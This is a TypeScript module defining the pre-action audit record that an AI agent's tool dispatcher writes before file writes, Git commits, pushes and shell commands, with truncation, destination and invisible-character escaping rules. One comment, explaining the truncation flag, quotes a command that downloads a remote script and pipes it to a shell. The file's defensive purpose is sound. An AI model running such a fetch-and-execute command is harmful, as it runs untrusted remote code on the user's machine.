// The record of an action that a tool is about to take (#36 and #37,
// Project Manager decision of 2026-12-07: a write or a shell start is
// recorded on the device before it happens, the record is flushed to disk at
// once, and an action whose record cannot be written is refused): the
// `tool_action_started` kind of the enforcement records, which the tool
// dispatcher (`tools/tool-dispatcher.ts`) makes before it runs the tool and
// the recorder (`file-recorder.ts`) writes to a file series of its own
// (Project Manager decision of 2026-12-14) and flushes. It lives with the
// format of the records, as the record of an allowed tool call
// (`tool-call-record.ts`) and the record of a context walk
// (`context-walk-record.ts`) do; the dispatcher imports it from here.
//
// Under the version rule of the Project Manager's decision of 2026-11-26
// (`ENFORCEMENT_RECORD_FORMAT_VERSION` in `file-recorder.ts`), this kind was
// added under format version 1, and the lines of the kinds before it did not
// change. Its field `subjectEscaped` (Project Manager decision of
// 2026-12-23 on #36 and #37) is a new field of an existing kind, which
// raised the version to 2. Its field `callId` (Project Manager decisions of
// 2026-12-23 on #36), the ID of the call, which the `tool_call_allowed` line
// of the same call holds as well (`tool-call-record.ts`), and so does the
// `shell_start_allowed` line that the enforcement point writes for an
// allowed `run_command` (`enforcement.ts`), joined version 2 before any
// release had written a line of version 2, so the version stayed 2, and so
// did its field `destination`, where a push sends its commits (Project
// Manager decision of 2026-12-23 on #36), which only the line of a push
// holds.
import type {
  AgentId,
  Capability,
  ProviderConnectionId,
  RepositoryId,
  RunId,
} from "@mymandev/protocol";
import type { MutatingCapability } from "@mymandev/permissions";

/**
 * What an action acts on, a closed list (Project Manager decision of
 * 2026-12-07):
 *
 * - `path`: a path tool, such as a write tool. The subject is the path that
 *   the call names, relative to the repository's top-level folder, as a
 *   tool call's path is recorded (`tool-call-record.ts`).
 * - `command`: a shell tool. The subject is the first
 *   `MAX_RECORDED_COMMAND_BYTES` of the command's text.
 *
 * A value may be added under the same format version; a reader accepts a
 * value that it does not know. A tool's kind never changes with its input:
 * a write tool names a path and a shell tool a command, so the kind is
 * declared with the tool (`recordSubject` of `defineTool`).
 */
export const TOOL_ACTION_SUBJECT_KINDS = Object.freeze([
  "path",
  "command",
] as const);
export type ToolActionSubjectKind = (typeof TOOL_ACTION_SUBJECT_KINDS)[number];

/**
 * The subject kind that a tool of each mutating capability declares
 * (`CAPABILITY_MUTATES` and `MUTATING_CAPABILITIES` of
 * `@mymandev/permissions`), which the tool registry holds every such tool
 * to (`createToolRegistry` in `tools/tool-dispatcher.ts`): a shell names a
 * command, and a write, a commit, and a push name a path. The table is
 * total over the mutating capabilities, so a capability that becomes
 * mutating does not compile until its kind is chosen.
 *
 * A commit and a push name no command and no file of their own, and
 * `TOOL_ACTION_SUBJECT_KINDS` has no value that fits them. They declare
 * `path` all the same, and the path is the part of the working tree that
 * the action covers, `.` for the whole repository, as a tool call's path
 * names the repository's top-level folder (`tool-call-record.ts`). A kind
 * of their own was the other choice: its subject would say nothing that
 * the record's `repositoryId` does not already say, and every reader would
 * have to learn a value whose text is empty of information, so the one
 * rule for every action on files is kept instead.
 *
 * Which path a commit or a push names is fixed, so that two such tools
 * never choose differently and a reader always knows what the subject
 * means: the subject is `.` unless the action covers exactly one path, in
 * which case it is that path. A commit of one file is that file's path; a
 * commit of three files, of everything staged, or of the whole working
 * tree, and a push, which covers whatever the commits hold, are `.`. Without
 * the rule, "the part of the working tree the action covers" has no value
 * for an action over several paths.
 *
 * The table constrains `recordSubject` only, and says nothing about
 * `recordPath`: the `tool_call_allowed` record of a call of a mutating
 * capability may still hold `path: null`, so the action record is the
 * audit line of what the action named.
 *
 * Where a push sends its commits is not its subject: its record holds it in
 * a field of its own (`destination`, `DESTINATION_CAPABILITY`).
 */
export const MUTATING_SUBJECT_KINDS = Object.freeze({
  "repo.write": "path",
  "git.commit": "path",
  "git.push": "path",
  "terminal.execute": "command",
} as const satisfies Record<MutatingCapability, ToolActionSubjectKind>);

/**
 * The most of a command's text that a record holds: its first 1 KiB,
 * counted in the bytes of UTF-8 and cut without splitting a character
 * (Project Manager decision of 2026-12-07). The bound is on the subject as
 * the record writes it: of an escaped subject (`escapeSubjectText`), the
 * escapes count with their own bytes, and the cut never splits one, so an
 * escaped subject holds less of the command than a plain one and is never
 * longer than the bound. A record whose subject was cut says so
 * (`subjectTruncated`), so that a long command is never read as the short
 * one it begins with. The command's output is never recorded, and neither
 * is a file's content.
 */
export const MAX_RECORDED_COMMAND_BYTES = 1024;

/**
 * Where a push sends its commits, as the record of its action holds it
 * (#36, Project Manager decision of 2026-12-23): the remote's name and the
 * ref that the push updates, exactly as the push takes them from the
 * branch's upstream configuration (`branch.<name>.remote` and
 * `branch.<name>.merge`) and then names them to Git. The push resolves them
 * before its action is recorded, and runs with the values recorded, reading
 * neither again (`tools/git-tools.ts`).
 *
 * The remote's URL is never recorded: it can hold a credential, and the
 * push reads it only to see that it is set. Git resolves the remote's URL or
 * URLs when it pushes, from the configuration at that moment:
 * `remote.<name>.url`, one or more `remote.<name>.pushurl`, all of which a
 * push updates, `url.<base>.insteadOf`, which rewrites a push URL as well,
 * and `url.<base>.pushInsteadOf`; the last three only from the person's own
 * configuration, because a push is refused when the repository's own sets one
 * of them for it (Project Manager decision of 2026-12-28, #450). So the
 * record tells a push to a remote that the agent added under a name of its
 * own from a push to the project's remote, but not a push to a remote that
 * kept its name and was pointed elsewhere: a change of a remote's URL
 * settings, by a terminal command for example, is shown only by that
 * command's own record.
 *
 * Both texts are held to the push's own rules
 * (`tools/git-push-destination.ts`): a remote's name of at most 100
 * characters and a ref under `refs/heads/` of at most 241, of ASCII
 * letters, digits, and a few marks only. So a destination holds no
 * character that a reader would not see (`isInvisibleCharacter`) and no
 * `<`, is never escaped and never cut, and a reader reads it as it is. The
 * push refuses a destination outside the rules (`no_upstream`) before
 * anything is recorded or pushed, so no destination is ever recorded in
 * part.
 */
export interface ToolActionDestination {
  /** The remote's name (`branch.<name>.remote`), never its URL. */
  readonly remote: string;
  /** The ref that the push updates (`branch.<name>.merge`). */
  readonly ref: string;
}

/**
 * The capability whose actions are recorded with their destination: a
 * push, the one action that sends what it acts on away from the device.
 * The line of an action of this capability must hold `destination`, and
 * the line of an action of any other capability must not. A tool of this
 * capability prepares its action, which gives the destination, and no tool
 * of another capability does (`prepare` of `defineTool`).
 */
export const DESTINATION_CAPABILITY = "git.push" satisfies MutatingCapability;

/**
 * An action that a tool is about to take, as the dispatcher records it after
 * the enforcement point allowed the call and before the tool runs (#36,
 * #37, Project Manager decision of 2026-12-07). It holds IDs, the tool's
 * name, its capability, what the action acts on, and the time: never a
 * file's content, a command's output, or an answer.
 *
 * A `command` subject may hold a secret. It is the text that the agent
 * typed, recorded as it is up to `MAX_RECORDED_COMMAND_BYTES`, so it may
 * hold absolute paths, the person's home directory, a token or password
 * given on a command line or in an environment variable, and content that a
 * heredoc writes into a file. That is the point of the record: a line that
 * did not say what was about to run would be worth nothing. What protects it
 * is the file and not its content: the folder and the files are the owner's
 * only (0o700 and 0o600), on Windows they inherit the access rules of the
 * local data folder in the person's own profile under `%LOCALAPPDATA%`,
 * which no roaming profile copies, and nothing in these files leaves the
 * device yet. What a `command` subject may hold is an input to the upload
 * slice of #37, which decides what may travel to the server. A `path`
 * subject is never absolute: the dispatcher and the recorder both hold it to
 * the lexical path rules.
 *
 * A `path` subject is the path that the call named, as those rules read it,
 * recorded before the repository's folder resolves and before anything is
 * opened. A reader must read it as the named target of an action that was
 * about to be tried, never as the file that changed.
 */
export interface ToolActionRecord {
  readonly kind: "tool_action_started";
  /**
   * The ID of the call that takes the action (`TOOL_CALL_ID_PATTERN` of
   * `tool-call-record.ts`), made by the dispatcher once for the call before
   * the check, and so before this record. The `tool_call_allowed` record of
   * the same call, written once the call has its answer, holds the same ID,
   * and so does the `shell_start_allowed` record that the enforcement point
   * writes at the check of an allowed `run_command`, so a reader matches an
   * action and a shell start to their call by it, also for two calls of one
   * tool in one run at once, which the run and the tool cannot tell apart.
   */
  readonly callId: string;
  /** The tool's name (`TOOL_NAME_PATTERN`). */
  readonly tool: string;
  /** The capability that the tool needs, which the check allowed. */
  readonly capability: Capability;
  /** Which subject the tool has, declared with the tool. */
  readonly subjectKind: ToolActionSubjectKind;
  /**
   * What the action acts on: for `path`, the path relative to the
   * repository's top-level folder in POSIX form, as it passed
   * `parseRepositoryPath`; for `command`, the first
   * `MAX_RECORDED_COMMAND_BYTES` of the command's text. A text that holds a
   * character that a reader would not see (`isInvisibleCharacter`) is
   * written in the escaped form (`escapeSubjectText`, `subjectEscaped`).
   * The dispatcher writes no record without a subject: a call whose subject
   * does not come out as text that may be recorded is refused before the
   * action, and nothing runs. The field stays nullable for a reader of the
   * files written before that rule.
   */
  readonly subject: string | null;
  /**
   * Whether `subject` is only the beginning of what the action acts on,
   * because the text was longer than `MAX_RECORDED_COMMAND_BYTES`. Only a
   * command's text is cut, so it is false for every `path` subject and for
   * a record without a subject. Without it a command of 40 KiB and the 1
   * KiB command that it begins with would write the same line, and
   * `echo <1 KiB>; curl http://host/x | sh` would read as a harmless echo.
   */
  readonly subjectTruncated: boolean;
  /**
   * Whether `subject` is written in the escaped form (`escapeSubjectText`),
   * because the text that the action acts on holds a character that a
   * reader would not see (`isInvisibleCharacter`: `\p{Cf}`, `\p{DI}`,
   * `\p{Zl}`, or `\p{Zp}`; Project Manager decisions of 2026-12-14 and
   * 2026-12-23). A reader decodes an escaped subject, and only an escaped
   * one, with `subjectTextOf` or `unescapeSubjectText`, and reads any other
   * subject as it is. It is false for a subject without such a character
   * and for a record without a subject. It says what the action's text
   * holds, not only what the record kept: a command whose only such
   * character lies beyond the cut is still escaped, and the line then tells
   * a reader that the part it does not show holds one.
   */
  readonly subjectEscaped: boolean;
  /**
   * Where the action sends what it acts on (`ToolActionDestination`): on
   * the line of a push (`DESTINATION_CAPABILITY`), and on no other line.
   * The field joined format version 2 before any release had written a line
   * of version 2, so a line of version 1, and a push's line of version 2
   * that a development build of `develop` wrote before the field, has none:
   * a reader checks for the field rather than the version.
   */
  readonly destination?: ToolActionDestination;
  readonly runId: RunId;
  readonly agentId: AgentId;
  /** The repository of the allowed request. */
  readonly repositoryId: RepositoryId;
  readonly providerConnectionId: ProviderConnectionId | null;
  /** The time at which the record was made, before the action. */
  readonly at: string;
}

/**
 * What a subject's text gives: the text to record, which is never empty, or
 * a refusal, after which the dispatcher refuses the call (`record_failed`,
 * recorded as `record_refused`) and the action does not run. There is no
 * third answer: a subject that does not come out is a refusal, never a
 * record without a subject. Whether a tool has a subject at all is said by
 * the tool, not by its input (`recordSubject` of `defineTool`).
 */
export type ToolActionSubjectText =
  | {
      readonly ok: true;
      readonly subject: string;
      /** Whether the subject is only the beginning of the text given. */
      readonly truncated: boolean;
      /** Whether the subject is written in the escaped form. */
      readonly escaped: boolean;
    }
  | { readonly ok: false };

const REFUSED: ToolActionSubjectText = Object.freeze({ ok: false } as const);

/**
 * The characters that a reader of a record would not see as they are, by the
 * Project Manager's decision of 2026-12-23 on #36, which widened the format
 * characters of 2026-12-14 to these four properties: the Unicode format
 * characters (`\p{Cf}`: a zero-width character such as U+200B, U+200C, or
 * U+200D, a bidi override or isolate, the soft hyphen, the BOM, a tag
 * character), the default ignorable code points (`\p{DI}`: besides most
 * format characters, the variation selectors, the combining grapheme joiner
 * U+034F, the Hangul fillers U+115F, U+1160, U+3164, and U+FFA0, and the
 * code points that Unicode keeps for more of them), the line separator
 * U+2028 (`\p{Zl}`), and the paragraph separator U+2029 (`\p{Zp}`). Each
 * of them shows nothing, or moves or breaks the text around it, where a
 * reader looks, so a text that holds one could show a reader another
 * command or path than the one that an action acts on.
 *
 * The set is defined here once, for every rule that holds a text to it: an
 * action's subject writes each of these characters visibly
 * (`escapeSubjectText`), a tool call's path that holds one is recorded as
 * null (`isRecordablePathText` of `tool-call-record.ts`), the shell tool
 * takes no command of nothing but these characters and whitespace
 * (`shell-tools.ts`), and the Git tools take no commit message of nothing
 * but them and whitespace (`git-tools.ts`).
 *
 * It is the writer's set, at the Unicode version of the engine that runs
 * it: a later version may give these properties more characters, so a line
 * written by another version may escape more or fewer of them. A reader
 * never needs the set: it decodes an escaped subject by its notation alone
 * (`unescapeSubjectText`).
 *
 * Some characters show as blank and are not in the set, so they are written
 * as they are: the braille pattern blank U+2800, the musical symbol null
 * notehead U+1D159, and the Khitan small script filler U+16FE4, a combining
 * mark; and the spaces of `\p{Zs}` other than U+0020, such as U+00A0 or
 * U+3000, which show as a space that a reader cannot tell from U+0020.
 */
const INVISIBLE_CHARACTER = /[\p{Cf}\p{DI}\p{Zl}\p{Zp}]/u;

/**
 * Whether one character, a code point given as a string, is one that a
 * reader would not see as it is (`INVISIBLE_CHARACTER`).
 */
export function isInvisibleCharacter(character: string): boolean {
  return INVISIBLE_CHARACTER.test(character);
}

/** Whether a text holds a character that a reader would not see as it is. */
export function holdsInvisibleCharacter(text: string): boolean {
  return INVISIBLE_CHARACTER.test(text);
}

/** The character that begins an escape, and is itself escaped. */
const ESCAPE_START = "<";

/**
 * One escape at the start of a text, with the hexadecimal digits it holds.
 * An escape is at most eight characters long: `<`, six digits, and `>`.
 */
const ESCAPE = /^<([0-9A-F]{4,6})>/u;

/** The most characters that one escape takes. */
const MAX_ESCAPE_LENGTH = 8;

/**
 * How a subject is written when the text that the action acts on holds a
 * character that a reader would not see (`isInvisibleCharacter`: a format
 * character such as U+200C, a variation selector, a Hangul filler, a line
 * or paragraph separator), by the Project Manager's decisions of 2026-12-14
 * and 2026-12-23 on #36 and #37: the action runs with its text as it is,
 * and its record holds that text with each such character written visibly,
 * as `<`, the character's code point in hexadecimal with the digits `0` to
 * `9` and `A` to `F`, at least four of them and no more leading zeros than
 * that, and `>`. U+200C is written `<200C>`, U+FEFF `<FEFF>`, U+2028
 * `<2028>`, and U+E0001 `<E0001>`. A `<` of the text itself is written the
 * same way, `<003C>`, so in an escaped subject every `<` begins an escape
 * and nothing else does; `>` and every other character stand for
 * themselves. A reader decodes an escaped subject by replacing each escape
 * with the character it numbers (`unescapeSubjectText`), and gets the text
 * back exactly: `a<200C>b` is `a`, U+200C, and `b`, and `a<003C>200C>b` is
 * the eight characters `a<200C>b` that an agent typed. A subject whose text
 * holds no such character is never escaped, and a `<` in it is itself; the
 * record's `subjectEscaped` says which of the two a subject is, so the same
 * characters are never read both ways. The notation, the escaping of `<`,
 * and the field's name are the Project Manager's decision of 2026-12-23.
 *
 * The form is the shortest that names a code point plainly in characters
 * that JSON writes as they are, with no `\` or `"` for the line to escape a
 * second time: six bytes for a character of the Basic Multilingual Plane,
 * as many as JSON spends on a line separator (`\u2028`), and seven for one
 * of two code units. So the longest path that a tool takes still fits the
 * line bound of 8 KiB when every character of it is escaped. `<U+200C>`
 * would read more plainly, but at eight bytes a path of about 1,000 such
 * characters would no longer fit, and its write would be refused. A path
 * never holds `<`, which the lexical path rules refuse as a character that
 * Windows reserves, so in an escaped path only the characters of the set
 * change.
 */
export function escapeSubjectText(text: string): string {
  let escaped = "";
  for (const character of text) {
    escaped += isEscapedCharacter(character) ? escapeOf(character) : character;
  }
  return escaped;
}

/**
 * The text that an escaped subject stands for, or null when `subject` is
 * not in the notation of `escapeSubjectText`: a `<` that begins no escape,
 * an escape with lower-case digits, with fewer than four digits or more
 * than six, or with more leading zeros than four digits need (`<0200C>`),
 * an escape of a surrogate or of no code point (`<D800>`, `<110000>`), or a
 * lone surrogate written as it is.
 *
 * It checks the notation only, and never which characters the writer
 * escapes, so a reader of any Unicode version decodes every line the same
 * way: a reader whose engine knows more or fewer characters of the escaped
 * set (`isInvisibleCharacter`) still takes a line that another version
 * wrote. So it also decodes forms that the writer never makes, an escape of
 * a character outside the set (`<0041>` is `A`) or a character of the set
 * written as it is; the recorder refuses those when it writes a line
 * (`file-recorder.ts`), with the set of its own engine.
 *
 * **Decode a subject only when its record's `subjectEscaped` is true.** The
 * notation is valid text of its own: the subject `a<003C>b` of a record
 * whose `subjectEscaped` is false is the eight characters as they are, and
 * decoding it would give `a<b` with no sign of the error. `subjectTextOf`
 * reads the flag and the subject together, and is the safer call.
 */
export function unescapeSubjectText(subject: string): string | null {
  if (!subject.isWellFormed()) {
    return null;
  }
  let text = "";
  let from = 0;
  for (;;) {
    const at = subject.indexOf(ESCAPE_START, from);
    if (at === -1) {
      return text + subject.slice(from);
    }
    const escape = ESCAPE.exec(subject.slice(at, at + MAX_ESCAPE_LENGTH));
    const digits = escape?.[1];
    if (digits === undefined || (digits.length > 4 && digits.startsWith("0"))) {
      return null;
    }
    const code = Number.parseInt(digits, 16);
    if (code > 0x10ffff || (code >= 0xd800 && code <= 0xdfff)) {
      return null;
    }
    text += subject.slice(from, at) + String.fromCodePoint(code);
    from = at + digits.length + 2;
  }
}

/**
 * The text that a `tool_action_started` record's subject stands for: the
 * subject decoded when `subjectEscaped` is true (`unescapeSubjectText`), and
 * the subject as it is when it is false or missing, as it is in a line of
 * format version 1, which never escaped a subject. Null for a record without
 * a subject, and for an escaped subject that is not in the notation.
 */
export function subjectTextOf(record: {
  readonly subject: string | null;
  readonly subjectEscaped?: boolean | undefined;
}): string | null {
  if (record.subject === null) {
    return null;
  }
  return record.subjectEscaped === true
    ? unescapeSubjectText(record.subject)
    : record.subject;
}

/** Whether a character is written as an escape in an escaped subject. */
function isEscapedCharacter(character: string): boolean {
  return character === ESCAPE_START || isInvisibleCharacter(character);
}

/** The escape of one character: `<`, its code point in hexadecimal, `>`. */
function escapeOf(character: string): string {
  const code = character.codePointAt(0) ?? 0;
  return `<${code.toString(16).toUpperCase().padStart(4, "0")}>`;
}

/** A Unicode combining mark, which belongs to the character before it. */
const COMBINING_MARK = /^\p{M}$/u;

/** One character of a subject's text, as the subject writes it. */
interface SubjectUnit {
  /** The character, or its escape. */
  readonly written: string;
  /** The bytes of UTF-8 of `written`. */
  readonly bytes: number;
  /** Whether the character is a combining mark, escaped or not. */
  readonly mark: boolean;
}

/**
 * How many of `units`, from the first, a subject of at most `max` bytes of
 * UTF-8 keeps: as many whole units as fit, so that the cut never splits a
 * character or an escape, and then, while the first unit left out is a
 * combining mark, one fewer, so that the last character kept is one that
 * the text holds. A cut between `e` and U+0301 would otherwise record `ae`
 * for `ae` with an acute accent, a character that the command does not
 * hold. An escape is one unit, and it is a mark when the character that it
 * stands for is one. So a mark after an escaped character leaves the whole
 * escape out with it, and an escaped mark leaves its base character out
 * with it: the variation selectors and the combining grapheme joiner are
 * marks of the escaped set (`\p{Mn}` and `\p{DI}`), and a cut between
 * U+2764 and its `<FE0F>` keeps neither, so a record never shows a base
 * character without the selector that the text gives it.
 *
 * Stepping back can leave nothing, for a text of nothing but combining
 * marks; the subject is then refused, since no truthful prefix of it can be
 * recorded.
 */
function keptUnits(units: readonly SubjectUnit[], max: number): number {
  let bytes = 0;
  let kept = 0;
  for (const unit of units) {
    if (bytes + unit.bytes > max) {
      break;
    }
    bytes += unit.bytes;
    kept += 1;
  }
  while (kept > 0 && units[kept]?.mark === true) {
    kept -= 1;
  }
  return kept;
}

/**
 * The subject of an action's record: the text as it is recorded, or a
 * refusal, after which the action does not run.
 *
 * - No text, empty text, or anything that is not text: refused. A tool
 *   that declares a subject acts on the device, so an action whose subject
 *   is not known is never recorded and never happens.
 * - A lone surrogate, which UTF-8 cannot hold: refused, and the action does
 *   not run. Unlike a tool call's path, which is recorded as null while the
 *   read still happens (`tool-call-record.ts`), an action must be recorded
 *   truthfully before it happens.
 * - A character that a reader would not see (`isInvisibleCharacter`:
 *   `\p{Cf}`, `\p{DI}`, `\p{Zl}`, or `\p{Zp}`): the whole subject is
 *   written in the escaped form (`escapeSubjectText`), and `escaped` says so
 *   (Project Manager decisions of 2026-12-14 and 2026-12-23, for a command
 *   and for a path alike). The action itself runs with its text as it is.
 *   Before the decisions a subject with a format character was refused,
 *   since the character would show a reader of the record another subject
 *   than the one the action acts on; written visibly, it no longer can.
 * - A command is cut to `MAX_RECORDED_COMMAND_BYTES` of the subject as
 *   written, escapes included, and `truncated` says whether it was; a path
 *   is given whole, which the dispatcher has already held to the lexical
 *   path rules and the recorder validates again.
 */
export function recordableSubject(
  kind: ToolActionSubjectKind,
  text: string | null,
): ToolActionSubjectText {
  if (typeof text !== "string" || text === "" || !text.isWellFormed()) {
    return REFUSED;
  }
  const escaped = holdsInvisibleCharacter(text);
  const units: SubjectUnit[] = [];
  for (const character of text) {
    const written =
      escaped && isEscapedCharacter(character)
        ? escapeOf(character)
        : character;
    units.push({
      written,
      bytes: Buffer.byteLength(written, "utf8"),
      mark: COMBINING_MARK.test(character),
    });
  }
  // Only a command's text is cut, so a path is never truncated.
  const kept =
    kind === "command"
      ? keptUnits(units, MAX_RECORDED_COMMAND_BYTES)
      : units.length;
  if (kept === 0) {
    return REFUSED;
  }
  return Object.freeze({
    ok: true,
    subject: units
      .slice(0, kept)
      .map((unit) => unit.written)
      .join(""),
    truncated: kept < units.length,
    escaped,
  } as const);
}
